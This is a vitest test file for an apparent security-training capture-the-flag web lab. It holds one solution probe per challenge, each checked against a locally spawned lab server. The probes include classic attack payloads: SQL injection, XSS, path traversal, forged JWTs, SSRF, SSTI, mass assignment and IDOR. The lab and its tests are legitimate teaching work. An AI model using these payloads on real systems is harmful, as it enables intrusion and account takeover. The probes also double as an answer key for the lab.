import { spawn, type ChildProcess } from "node:child_process";
import { readFile } from "node:fs/promises";
import { AddressInfo } from "node:net";
import { createServer } from "node:http";
import { afterEach, describe, expect, it } from "vitest";
import { challenges } from "@/content/challenges";

const labProcesses: ChildProcess[] = [];

type Probe = {
  path?: string;
  method?: string;
  headers?: Record<string, string>;
  body?: string;
  expectHeader?: string;
};

const solutionProbes: Record<string, Probe> = {
  "welcome-flag": {},
  "robots-map": { path: "/hidden-map" },
  "source-diving": { path: "/api/debug" },
  "network-header": { expectHeader: "x-flag" },
  "agent-check": { headers: { "user-agent": "WhiteHatBrowser" } },
  "method-gate": { path: "/gate", method: "PUT" },
  "cookie-admin": { headers: { cookie: "role=admin" } },
  "signed-session": { headers: { cookie: "session=eyJ1c2VyIjoiYWRtaW4ifQ.fake" } },
  "default-login": { method: "POST", body: "username=admin&password=changeme" },
  "reset-logic": { method: "POST", body: "user=admin" },
  "sqli-login": { method: "POST", body: "username=' OR '1'='1&password=x" },
  "sqli-union": { path: "/?q=union" },
  "reflected-xss": { path: "/?name=%3Cscript%3Ealert(1)%3C%2Fscript%3E" },
  "stored-xss": { method: "POST", body: "comment=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E" },
  "invoice-idor": { path: "/invoice/1002" },
  "profile-idor": { path: "/api/profile?id=1" },
  "path-traversal": { path: "/?file=../flag.txt" },
  "upload-filter": { method: "POST", body: "filename=shell.php.txt" },
  "capstone-enum": { path: "/capstone-start", headers: { "x-lab-key": "open-sesame", cookie: "role=learner-admin" } },
  "capstone-chain": { path: "/report?id=7331" },
  "jwt-claim-tamper": { headers: { cookie: "token=eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoiYWRtaW4ifQ" } },
  "jwt-alg-none": {
    headers: { cookie: "token=eyJhbGciOiJub25lIn0.eyJzdWIiOiJndWVzdCIsInJvbGUiOiJhZG1pbiJ9." }
  },
  "csrf-dangerous-get": { path: "/transfer?to=attacker" },
  "csrf-token-reuse": { method: "POST", body: "csrf=static-token&action=promote" },
  "ssrf-local-metadata": { path: "/?url=http%3A%2F%2F127.0.0.1%2Fmetadata%2Fflag" },
  "ssrf-redirect-bypass": {
    path: "/?url=https%3A%2F%2Fsafe.example%2Fredirect%3Fnext%3Dhttp%3A%2F%2F127.0.0.1%2Fmetadata%2Fflag"
  },
  "graphql-introspection": { method: "POST", body: JSON.stringify({ query: "{ secretNote }" }) },
  "graphql-bola": { method: "POST", body: JSON.stringify({ query: "{ report(id: 201) { flag } }" }) },
  "api-mass-assignment": {
    path: "/profile",
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ displayName: "learner", isAdmin: true })
  },
  "api-field-level": { path: "/api/account?debug=true" },
  "file-magic-bytes": { method: "POST", body: "content=89504e47" },
  "zip-slip": { path: "/?entry=..%2Fpublic%2Fflag.txt" },
  "ssti-detect": { path: "/?name=%7B%7B7*7%7D%7D" },
  "ssti-sandbox-escape": { path: "/?tpl=%7B%7BreadSecret()%7D%7D" },
  "chain-token-api": { path: "/api/reports?id=9001", headers: { cookie: "role=admin" } },
  "chain-file-ssrf": { path: "/fetch?url=internal%3A%2F%2Fflag" }
};

afterEach(() => {
  for (const child of labProcesses.splice(0)) {
    child.kill();
  }
});

describe("lab flag coverage", () => {
  it("has a solution probe for every learning challenge", () => {
    expect(Object.keys(solutionProbes).sort()).toEqual(challenges.map((challenge) => challenge.slug).sort());
  });

  it("allows every learning challenge in the runner", async () => {
    const runnerSource = await readFile("runner/server.mjs", "utf8");
    for (const challenge of challenges) {
      expect(runnerSource).toContain(`"${challenge.slug}"`);
    }
  });

  it("serves a hidden WHITEHAT flag for every challenge", async () => {
    for (const challenge of challenges) {
      const port = await freePort();
      const baseUrl = `http://127.0.0.1:${port}`;
      const expectedFlag = `WHITEHAT{test_${challenge.slug.replaceAll("-", "_")}}`;
      const child = spawn("node", ["challenges/web-lab/server.mjs"], {
        env: { ...process.env, PORT: String(port), CHALLENGE_SLUG: challenge.slug, FLAG: expectedFlag },
        stdio: ["ignore", "ignore", "pipe"]
      });
      labProcesses.push(child);

      await waitForHealth(baseUrl, child);
      const probe = solutionProbes[challenge.slug];
      const response = await fetch(`${baseUrl}${probe.path ?? "/"}`, {
        method: probe.method ?? "GET",
        headers: probe.headers,
        body: probe.body,
        redirect: "manual"
      });
      const body = await response.text();
      const target = probe.expectHeader ? response.headers.get(probe.expectHeader) : body;

      expect(target, `${challenge.slug} should expose its hidden flag`).toContain(expectedFlag);
      child.kill();
      labProcesses.pop();
    }
  }, 15_000);
});

async function freePort() {
  return new Promise<number>((resolve, reject) => {
    const server = createServer();
    server.on("error", reject);
    server.listen(0, "127.0.0.1", () => {
      const address = server.address() as AddressInfo;
      server.close(() => resolve(address.port));
    });
  });
}

async function waitForHealth(baseUrl: string, child: ChildProcess) {
  const deadline = Date.now() + 5_000;
  let stderr = "";
  child.stderr?.on("data", (chunk) => {
    stderr += String(chunk);
  });

  while (Date.now() < deadline) {
    if (child.exitCode !== null) throw new Error(`lab exited early: ${stderr}`);
    try {
      const response = await fetch(`${baseUrl}/health`);
      if (response.ok) return;
    } catch {
      // Keep polling until the short startup deadline.
    }
    await new Promise((resolve) => setTimeout(resolve, 50));
  }

  throw new Error(`lab did not start: ${stderr}`);
}
